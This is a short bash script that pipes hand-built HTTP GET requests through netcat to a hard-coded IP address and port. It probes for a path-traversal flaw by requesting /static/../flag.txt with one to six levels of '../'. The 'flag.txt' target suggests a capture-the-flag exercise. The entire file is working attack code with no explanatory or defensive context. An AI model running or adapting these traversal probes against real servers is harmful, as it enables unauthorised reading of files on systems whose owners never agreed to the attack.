#!/bin/bash
echo "Testing /static/../flag.txt:"
printf 'GET /static/../flag.txt HTTP/1.0\r\nHost: x\r\n\r\n' | timeout 15 nc 45.56.66.96 7789 2>/dev/null

echo ""
echo "Testing /static/../../flag.txt:"
printf 'GET /static/../../flag.txt HTTP/1.0\r\nHost: x\r\n\r\n' | timeout 15 nc 45.56.66.96 7789 2>/dev/null

echo ""
echo "Testing /static/../../../flag.txt:"
printf 'GET /static/../../../flag.txt HTTP/1.0\r\nHost: x\r\n\r\n' | timeout 15 nc 45.56.66.96 7789 2>/dev/null

echo ""
echo "Testing /static/../../../../flag.txt:"
printf 'GET /static/../../../../flag.txt HTTP/1.0\r\nHost: x\r\n\r\n' | timeout 15 nc 45.56.66.96 7789 2>/dev/null

echo ""
echo "Testing /static/../../../../../flag.txt:"
printf 'GET /static/../../../../../flag.txt HTTP/1.0\r\nHost: x\r\n\r\n' | timeout 15 nc 45.56.66.96 7789 2>/dev/null

echo ""
echo "Testing /static/../../../../../../flag.txt:"
printf 'GET /static/../../../../../../flag.txt HTTP/1.0\r\nHost: x\r\n\r\n' | timeout 15 nc 45.56.66.96 7789 2>/dev/null
